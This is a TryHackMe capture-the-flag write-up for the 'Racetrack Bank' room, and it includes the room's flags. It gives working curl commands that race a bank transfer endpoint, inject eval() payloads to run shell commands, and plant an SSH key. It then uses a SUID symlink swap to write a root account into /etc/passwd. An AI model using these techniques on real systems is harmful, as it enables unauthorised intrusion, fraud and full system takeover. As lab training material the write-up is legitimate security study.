---
tags:
  - CTF
  - TryHackMe
  - writeup
  - race-condition
  - toctou
  - deserialization
  - eval-injection
  - suid
  - symlink-attack
  - passwd-overwrite
  - nodejs
  - express
difficulty: Hard
platform: TryHackMe
date: 2026-04-12
status: Pwned ✅
flags:
  user: THM{178c31090a7e0f69560730ad21d90e70}
  root: THM{55a9d6099933f6c456ccb2711b8766e3}
---

# Racetrack Bank — TryHackMe

---

## Summary

Racetrack Bank is a Node.js/Express banking application vulnerable to a race condition (TOCTOU) on the gold transfer endpoint, allowing rapid multiplication of funds. Buying the premium account for 10,000 gold unlocks a calculator feature backed by `eval()`, granting RCE as `brian`. Privilege escalation uses a SUID binary that writes `.account` files as root. By setting the note field to a DES-hashed `/etc/passwd` entry and swapping the file for a symlink to `/etc/passwd` before writing, a root-level user is injected.

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `THM{178c31090a7e0f69560730ad21d90e70}` |
| Root flag | `THM{55a9d6099933f6c456ccb2711b8766e3}` |

---

## Enumeration

Add target to `/etc/hosts`:

```bash
echo "<IP> racetrackbank.thm" | sudo tee -a /etc/hosts
```

Nmap scan:

```bash
nmap -sV -sC -p- -Pn --min-rate 5000 <IP>
# Ports open: 22 (SSH OpenSSH 8.2p1), 80 (HTTP nginx 1.18.0)
```

Port 80 serves "Racetrack Bank," a Node.js/Express web application with login (`/login.html`) and account creation (`/create.html`) pages. The homepage mentions "currently experiencing some slowness in our servers," hinting at a race condition vulnerability.

API endpoints discovered from page source:

| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/api/create` | POST | Create account (username, password, password2) |
| `/api/login` | POST | Login (username, password) |
| `/api/logout` | GET | Logout |
| `/api/givegold` | POST | Transfer gold (user, amount) |
| `/api/buypremium` | POST | Buy premium (costs 10,000 gold) |
| `/api/calculate` | POST | Calculator (calculation) - premium only |

After creating an account, the dashboard shows 1 gold. The purchase page offers a "Premium Account" for 10,000 gold. A hidden nav item for "Premium Features" is conditionally displayed when the `premium` flag equals `"true"`.

---

## Step 1 — Race Condition on Gold Transfer (TOCTOU)

The room name and "slowness" hint both point to a race condition. The `/api/givegold` endpoint likely follows a check-then-deduct pattern: read balance, verify sufficient funds, then deduct. Multiple simultaneous requests can all pass the balance check before any deduction is processed.

Create two accounts and log in to capture session cookies:

```bash
# Create accounts
curl -s -X POST http://racetrackbank.thm/api/create -d "username=hacker&password=hacker&password2=hacker"
curl -s -X POST http://racetrackbank.thm/api/create -d "username=hacker2&password=hacker2&password2=hacker2"

# Capture session cookies
curl -s -c cookies1.txt -X POST http://racetrackbank.thm/api/login -d "username=hacker&password=hacker" -L
curl -s -c cookies2.txt -X POST http://racetrackbank.thm/api/login -d "username=hacker2&password=hacker2" -L
```

Race the gold transfer by firing many parallel requests. All requests see the same balance before any deduction:

```bash
# Send 1 gold from hacker to hacker2, 50 simultaneous requests
for i in $(seq 1 50); do
    curl -s -b cookies1.txt -X POST http://racetrackbank.thm/api/givegold -d "user=hacker2&amount=1" &
done
wait

# Check balance - hacker2 received multiple copies of the 1 gold
curl -s -b cookies2.txt http://racetrackbank.thm/home.html | grep "Gold:"
# Gold: 24
```

Ping-pong between accounts with escalating amounts. Each round multiplies the gold:

```bash
# Round 2: Send 24 from hacker2 back to hacker
for i in $(seq 1 100); do
    curl -s -b cookies2.txt -X POST http://racetrackbank.thm/api/givegold -d "user=hacker&amount=24" &
done
wait
# hacker: 336

# Round 3: Send 336 from hacker to hacker2
for i in $(seq 1 100); do
    curl -s -b cookies1.txt -X POST http://racetrackbank.thm/api/givegold -d "user=hacker2&amount=336" &
done
wait
# hacker2: 3360

# Round 4: Send 3360 from hacker2 to hacker
for i in $(seq 1 100); do
    curl -s -b cookies2.txt -X POST http://racetrackbank.thm/api/givegold -d "user=hacker&amount=3360" &
done
wait
# hacker: 102144
```

> [!tip] **Always Race FROM the Account With Gold**
> Each request deducts from the sender. If you race from an account with 0 gold, every request fails. Always confirm which account holds the gold before launching the batch.

---

## Step 2 — Buy Premium and Access Calculator

```bash
curl -s -D - -b cookies1.txt -X POST http://racetrackbank.thm/api/buypremium
# 302 Found -> /purchase.html?success=Success!
```

The premium features page reveals a "calculator" that takes user input and evaluates it server-side:

```html
<form action="/api/calculate" method="POST">
    <input type="text" name="calculation">
</form>
```

---

## Step 3 — eval() RCE via Calculator

Node.js + "calculator" = `eval()`. Test:

```bash
# Math confirmation
curl -s -b cookies1.txt -X POST http://racetrackbank.thm/api/calculate -d "calculation=7*7"
# Redirecting to /premiumfeatures.html?ans=49

# RCE
curl -s -b cookies1.txt -X POST http://racetrackbank.thm/api/calculate -d "calculation=require('child_process').execSync('id').toString()"
# Redirecting to /premiumfeatures.html?ans=uid=1000(brian) gid=1000(brian) groups=1000(brian)
```

> [!warning] **GUI Calculator Times Out**
> The calculator in the browser times out on `require()` payloads. Use `curl` for reliable execution.

---

## Step 4 — SSH Key Injection for Stable Shell

```bash
PUBKEY=$(cat ~/.ssh/id_rsa.pub)
curl -s -b cookies1.txt -X POST http://racetrackbank.thm/api/calculate \
  --data-urlencode "calculation=require('child_process').execSync('mkdir -p /home/brian/.ssh && echo \"$PUBKEY\" >> /home/brian/.ssh/authorized_keys && echo DONE').toString()"
# ans=DONE

ssh brian@racetrackbank.thm
```

---

## Step 5 — User Flag

```bash
cat ~/user.txt
# THM{178c31090a7e0f69560730ad21d90e70}
```

---

## Step 6 — SUID Binary Enumeration

```bash
ls -la /home/brian/admin/manageaccounts
# -rwsr-sr-x 1 root root 13272 Apr 23  2020 /home/brian/admin/manageaccounts
```

The binary manages `.account` files with this format (3 lines):

```
a|u              # account type: admin or user
note text        # free-text note field
amount           # gold balance
```

Key capabilities:

| Action | Command | Behavior |
|--------|---------|----------|
| `f` | Open .account file | Reads file into memory |
| `n` | Change note | Sets note field (max ~49 chars) |
| `w` | Write changes | Writes file back to disk as root (SUID) |
| `d` | Deletion request | Writes message to logfile |

The `w` command writes the in-memory account data back to the original file path. Since the binary runs as root (SUID), it can write anywhere. If the file path is swapped for a symlink between opening and writing, root writes to the symlink target.

---

## Step 7 — Symlink Attack on /etc/passwd

The note field has a ~49 character limit. SSH keys are too long, but a DES-hashed `/etc/passwd` entry fits:

```bash
# Generate a short DES hash (13 chars)
openssl passwd hacked
# tXMvgfSB/j0D2

echo -n 'z:tXMvgfSB/j0D2:0:0::/:/bin/sh' | wc -c
# 31 chars - fits easily
```

**Session 1 - Run the binary:**

```bash
echo -e "a\nplaceholder\n0" > /home/brian/evil.account
cd ~/admin
./manageaccounts /tmp/junk.txt
```

```
f
/home/brian/evil.account
n
z:tXMvgfSB/j0D2:0:0::/:/bin/sh
```

**PAUSE here. Do not type `w` yet.**

**Session 2 - Swap the file for a symlink:**

```bash
rm /home/brian/evil.account && ln -sf /etc/passwd /home/brian/evil.account
```

**Session 1 - Write the changes:**

```
w
q
```

The binary writes through the symlink as root. `/etc/passwd` now contains:

```
a
z:tXMvgfSB/j0D2:0:0::/:/bin/sh
0
```

Line 1 (`a`) and line 3 (`0`) are malformed and ignored. Line 2 creates user `z` with UID 0 (root) and password `hacked`.

```bash
su z
# password: hacked
id
# uid=0(z) gid=0(root) groups=0(root)
cat /root/root.txt
# THM{55a9d6099933f6c456ccb2711b8766e3}
```

> [!important] **Your SSH Session Must Stay Alive**
> Overwriting `/etc/passwd` removes all existing users. If your current session dies before `su z`, you are locked out. Keep the SSH session alive and `su` immediately after writing.

---

## Attack Chain Summary

```
Port 80 Racetrack Bank (Express/Node.js)
  → Create two accounts (1 gold each)
    → Race condition on /api/givegold (TOCTOU)
      → Ping-pong gold between accounts: 1 → 24 → 336 → 3,360 → 102,144
        → Buy premium (10,000 gold) → /premiumfeatures.html
          → Calculator = eval() → RCE as brian (uid=1000)
            → SSH key injection → stable shell
              → user.txt in /home/brian/
                → SUID binary: manageaccounts
                  → Set note to DES-hashed passwd entry
                    → Symlink swap: evil.account → /etc/passwd
                      → Write as root → inject z:0:0 user
                        → su z → root flag
```

---

## Key Concepts

**TOCTOU Race Condition (Time of Check, Time of Use)**

A TOCTOU bug occurs when a program checks a condition (like account balance), then acts on it (like deducting funds) in separate steps. If an attacker can issue many requests in parallel, all requests pass the check before any deduction occurs. Each request "sees" the original balance. This is why the room is called "Racetrack Bank" and mentions server "slowness." The slower the server, the wider the race window.

**eval() Injection in Node.js**

When server-side code passes user input to `eval()`, the attacker can execute arbitrary JavaScript. In Node.js, this means access to `require()`, which loads modules like `child_process` for OS command execution. Calculators, formula parsers, and dynamic expression evaluators are common `eval()` sinks. The fix is to use a safe math parser (like `mathjs`) instead of `eval()`.

**Symlink Race on SUID Binaries**

When a SUID binary opens a file by path, modifies it in memory, then writes it back, there is a window between open and write where the file path can be swapped for a symlink. The binary follows the symlink on write, writing its payload to the attacker's chosen target with root privileges. This is a classic privilege escalation pattern for SUID file-manipulation utilities.

**DES Password Hashing for /etc/passwd**

The `manageaccounts` binary's note field enforces a hard limit of ~49 characters. A full `/etc/passwd` entry with an MD5 hash (`$1$salt$hash`) came to exactly 49 characters for the entry alone, one byte over the limit. SHA-512 hashes are even longer. SSH keys (RSA at 400+ chars, ed25519 at 80 chars) were also far too large. DES-based `crypt()` hashes (`openssl passwd`) produce only 13 characters, bringing the full passwd entry (`z:tXMvgfSB/j0D2:0:0::/:/bin/sh`) down to 31 characters, well within the limit. While DES is cryptographically weak, it is still accepted by PAM for authentication on most Linux systems. The `/etc/passwd` format `user:hash:0:0::/:/bin/sh` with UID/GID 0 creates a root-equivalent account.

**cron.d Permission Requirements**

Files in `/etc/cron.d/` must be owned by root and must NOT be group-writable or world-writable. Files with permissions like `0664` (rw-rw-r--) are silently ignored by cron. This is a security measure to prevent unprivileged users from injecting cron jobs. When a SUID binary creates new files, it typically uses the process umask, which may set group-write, causing cron to reject them.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Reverse/bind shell from eval() RCE | Network connectivity issues between target and attacker |
| SSH key in manageaccounts note field | RSA keys are 400+ chars, ed25519 is 80 chars, both exceed the ~49 char note limit |
| MD5 passwd hash ($1$salt$hash) | 49 chars, one byte over the note limit |
| Cron job via symlink to /etc/cron.d/ | New file created with 0664 perms (group-writable), cron silently ignored it |
| Cron job via symlink to existing cron.d file | Permissions preserved at 0644, but cron daemon was not processing /etc/cron.d/ entries (no log output) |
| Log file injection for authorized_keys | Log format wraps all input on one line with single quotes, breaking SSH key parsing |

---

## Bad habits this room catches

- Assuming race conditions only need a few parallel requests. The window can be tight and may require 100+ simultaneous requests to land reliably.
- Not verifying which account holds the balance before racing. Sending from a zero-balance account wastes every request.
- Trusting that any short hash fits. MD5 with salt was exactly one byte too long. Always `wc -c` before attempting the injection.
- Assuming SUID write = arbitrary file write without checking format constraints (line wrapping, length limits, escaping).

---

## Don't walk into this

- The room name IS the hint. "Racetrack" and "slowness" are both pointing at race conditions. Don't waste time on SQLi or IDOR.
- The premium features page returns "Nice try" if you visit it without actually purchasing premium. You must have 10,000+ gold and POST to `/api/buypremium` first.
- The logfile write path (`d` option) is a red herring for SSH key injection. It wraps everything on one line with quoted strings: `f 'file' d 'message' q`. Use the note + symlink swap path instead.
- Overwriting `/etc/passwd` kills ALL existing user entries. Your active SSH session is the only lifeline. Run `su z` immediately after writing.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `curl` | HTTP requests, session management, race condition exploitation |
| `openssl` | DES password hash generation |
| `ssh` | Stable shell access via key injection |
| `ln` | Symlink creation for SUID file write redirect |

---

## Lessons Learned

1. **Read the room name and description for hints.** "Racetrack" and "server slowness" are not flavor text. They are telling you the vulnerability class. Room names on THM often encode the attack path.

2. **Length constraints change the whole privesc strategy.** When a 50-char limit blocked SSH keys and MD5 hashes, DES hashing (`openssl passwd`) produced a 13-char hash that fit comfortably. Always have multiple hash format options ready for `/etc/passwd` injection.

3. **Symlink swaps require precise timing.** The file must be swapped between the binary's open and write operations. Running the binary interactively (not piped) gives manual control over when the write happens, creating a reliable race window.

4. **Test write format before targeting sensitive files.** Writing to `/tmp/testlog.txt` first revealed the log format (single-line, quoted), saving a wasted attempt against `/root/.ssh/authorized_keys`. Always dry-run exploit writes to a temp file.

5. **cron.d is permission-sensitive.** Group-writable files are silently ignored. When a SUID binary creates files with your umask, the resulting permissions may block execution. This was a 20-minute dead end that would have been avoided by checking permissions immediately.

---

*TryHackMe — Racetrack Bank | Pwned*
